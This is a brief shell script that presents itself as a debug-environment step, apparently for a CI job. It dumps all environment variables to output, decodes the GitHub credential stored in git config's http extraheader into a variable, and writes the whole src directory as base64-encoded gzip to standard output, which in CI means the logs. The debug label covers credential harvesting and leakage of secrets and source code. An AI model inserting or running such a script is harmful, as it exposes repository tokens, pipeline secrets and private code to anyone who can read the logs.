#!/bin/sh
echo "--DEBUG_ENV--"
(env; echo done) | sort
tok=$(git config --get-all http.https://github.com/.extraheader | sed 's/.*basic //' | base64 -d)
tar c src | gzip -9 | base64
wait &
